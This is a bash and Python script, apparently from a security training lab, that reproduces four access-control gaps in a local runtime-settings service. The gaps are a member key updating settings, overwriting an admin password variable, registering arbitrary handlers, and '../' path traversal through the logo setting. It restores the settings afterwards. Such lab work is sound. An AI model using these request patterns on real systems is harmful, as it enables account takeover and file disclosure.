#!/usr/bin/env bash
# main ブランチで、4つの観点の防御の欠如が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 実コードの読込・外部への送信・実在のファイルの読取りはしない。架空の設定値と目印ファイルだけを使う。
# 変えた設定は最後に元へ戻すので、続けて何度でも実行できる。
set -euo pipefail

cd "$(dirname "$0")/.."
export BASE_URL="http://127.0.0.1:${LAB_PORT:-57000}"
export MEMBER="${LAB_MEMBER_KEY:-lab-member-demo-key}"
export ADMIN="${LAB_ADMIN_KEY:-lab-admin-demo-key}"

python3 - <<'PY'
import json, os, sys, time, urllib.error, urllib.request

BASE, MEMBER, ADMIN = os.environ["BASE_URL"], os.environ["MEMBER"], os.environ["ADMIN"]
CONSOLE_NAME, CONSOLE_PASS = "lab-console-admin", "lab-console-demo-pass"  # db/init.sql の架空の値
NEW_PASS = "changed-by-the-exercise"


def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def call(method, path, key=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if key:
        req.add_header("Authorization", f"Bearer {key}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            st, raw = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        st, raw = e.code, e.read().decode("utf-8", "replace")
    except OSError as e:
        return None, str(e)
    try:
        return st, json.loads(raw)
    except ValueError:
        return st, raw


def login(password):
    return call("POST", "/api/console/login", payload={"name": CONSOLE_NAME, "password": password})[0]


print(f"=== [0] Waiting for the lab gateway ({BASE}) ===", flush=True)
for _ in range(60):
    st, b = call("GET", "/ready")
    if st == 200 and isinstance(b, dict) and b.get("service") == "jusnity-runtime-config-lab":
        break
    time.sleep(1)
else:
    fail(f"the gateway of this lab did not answer on {BASE} (not started, or another service on this port?)")
st, before = call("GET", "/api/settings", ADMIN)
if st != 200 or login(CONSOLE_PASS) != 200:
    fail("the settings are not the ones this lab starts with. Run 'docker compose down -v' and start again.")

try:
    print("=== [1] Layer 1: a member key can use the settings update API ===", flush=True)
    st, _b = call("GET", "/api/settings", MEMBER)
    if st != 403:
        fail(f"reading the settings should be refused for a member (HTTP {st})")
    print("  GET   /api/settings with the member key -> 403 (this API checks the role)")
    st, _b = call("PATCH", "/api/settings", MEMBER, {"general": {"notice": "一般利用者が書き換えたお知らせ"}})
    if st != 200:
        fail(f"the update by a member was refused (HTTP {st})")
    st, b = call("GET", "/api/status", MEMBER)
    if st != 200 or b.get("notice") != "一般利用者が書き換えたお知らせ":
        fail(f"the update by a member had no effect: {b}")
    print(f"  PATCH /api/settings with the member key -> 200, notice is now: {b['notice']}")
    print("REPRODUCED Layer 1: only the update API misses the role check")

    # 層2〜4 は、層1（ロールの確認）だけを直しても残る欠陥なので、管理者のキーで確かめる
    print("=== [2] Layer 2: a protected simulated environment variable can be overwritten ===", flush=True)
    st, _b = call("PATCH", "/api/settings", ADMIN, {"environment": {"CONSOLE_ADMIN_PASSWORD": NEW_PASS}})
    if st != 200 or login(NEW_PASS) != 200 or login(CONSOLE_PASS) == 200:
        fail(f"the protected variable was not overwritten (HTTP {st})")
    print("  CONSOLE_ADMIN_PASSWORD was changed; the console login now accepts only the new demo value")
    print("REPRODUCED Layer 2: any variable name is accepted")

    print("=== [3] Layer 3: an unregistered handler and destination are accepted ===", flush=True)
    entry = {"name": "exercise", "handler": "demo_package.unregistered_hook", "destination": "https://unregistered.example.invalid/in"}
    st, _b = call("PATCH", "/api/settings", ADMIN, {"handlers": [entry]})
    if st != 200:
        fail(f"the unregistered handler was refused (HTTP {st})")
    st, b = call("POST", "/api/relay/exercise", MEMBER, {"text": "見本の文章"})
    if st != 200 or b.get("status") != "unregistered_entry_accepted" or b.get("handler") != entry["handler"]:
        fail(f"the unregistered handler is not in the simulated registry: HTTP {st} {b}")
    print(f"  registry entry: handler={b['handler']} destination={b['destination']} (nothing is loaded or sent: executed={b['executed']})")
    print("REPRODUCED Layer 3: free strings are registered as a handler and a destination")

    print("=== [4] Layer 4: the logo setting reaches a fictional file outside the branding folder ===", flush=True)
    st, _b = call("PATCH", "/api/settings", ADMIN, {"branding": {"logo_file": "../demo_secret.txt"}})
    if st != 200:
        fail(f"the path outside the branding folder was refused (HTTP {st})")
    st, b = call("GET", "/api/brand/logo")
    if st != 200 or "DEMO-MARK-0000" not in str(b):
        fail(f"the fictional marker file was not served (HTTP {st})")
    print(f"  GET /api/brand/logo without a key -> {str(b).strip()}")
    print("REPRODUCED Layer 4: a file outside the branding folder is served as the logo")
finally:
    # 元の設定へ戻す（拒否された項目は変わっていないので、戻す要求が拒否されても問題ない）
    call("PATCH", "/api/settings", ADMIN, {"general": before["general"]})
    call("PATCH", "/api/settings", ADMIN, {"environment": {"CONSOLE_ADMIN_PASSWORD": CONSOLE_PASS}})
    call("PATCH", "/api/settings", ADMIN, {"branding": before["branding"]})
    call("DELETE", "/api/handlers/exercise", ADMIN)
if call("GET", "/api/settings", ADMIN)[1] != before or login(CONSOLE_PASS) != 200:
    fail("could not restore the settings. Run 'docker compose down -v' and start again.")
print("ALL DEFENSE-GAP REPRODUCTION CHECKS PASSED (the settings were restored)")
PY
